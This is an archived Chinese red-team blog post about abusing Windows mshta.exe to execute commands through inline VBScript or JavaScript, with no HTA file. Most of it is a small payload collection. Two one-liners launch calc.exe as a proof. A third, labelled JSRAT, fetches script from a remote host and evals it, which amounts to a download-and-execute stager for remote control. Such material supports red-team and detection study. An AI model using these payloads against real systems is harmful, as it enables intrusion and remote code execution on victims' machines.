---
title: Exec Commands Via Mshta.exe
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/Exec_Commands_Via_Mshta.html
published_at: '2016-06-24'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Red Team
- Hack
- 半吊子程序猿
- web
summary: 看用“世界上最好的编程语言”制作的敲诈者木马揭秘的时候发现，攻击者使用mshta来执行命令，之前没怎么接触过，查了查资料也不是很多，mshta是用来执行hta文件的，经过测试发现，其实没有hta文件，也可以通过mshta来执行命令的，经过几次测试发现mshta不仅可以使用vbscript，而且可以使用javascrip...
license: 版权归原作者所有
content_hash: sha256:9173ffdbd4c3e57436dce86a6b341024057dfe644a44629afb88564cc2fe7cbc
---

> **原文标题**：Exec Commands Via Mshta.exe
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/Exec_Commands_Via_Mshta.html>
> **发布日期**：2016-06-24 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

看[用“世界上最好的编程语言”制作的敲诈者木马揭秘](http://drops.wooyun.org/papers/17049)的时候发现，攻击者使用mshta来执行命令，之前没怎么接触过，查了查资料也不是很多，mshta是用来执行hta文件的，经过测试发现，其实没有hta文件，也可以通过mshta来执行命令的，经过几次测试发现mshta不仅可以使用vbscript，而且可以使用javascript来执行命令，整理payload如下：

VBSCRIPT EXEC

```gauss
mshta vbscript:CreateObject("Wscript.Shell").Run("calc.exe",0,true)(window.close)
```

JAVASCRIPT EXEC

```javascript
mshta javascript:"\..\mshtml,RunHTMLApplication ";document.write();h=new%20ActiveXObject("WScript.Shell").run("calc.exe",0,true);try{h.Send();b=h.ResponseText;eval(b);}catch(e){new%20ActiveXObject("WScript.Shell").Run("cmd /c taskkill /f /im mshta.exe",0,true);}
```

JSRAT

```accesslog
mshta javascript:"\..\mshtml,RunHTMLApplication ";document.write();h=new%20ActiveXObject("WinHttp.WinHttpRequest.5.1");h.Open("GET","http://192.168.2.101:9998/connect",false);try{h.Send();b=h.ResponseText;eval(b);}catch(e){new%20ActiveXObject("WScript.Shell").Run("cmd /c taskkill /f /im mshta.exe",0,true);}
```

Demo如下：

![请输入图片描述](./images/01.gif)

你猜猜还可以怎么玩儿？ 2333333.
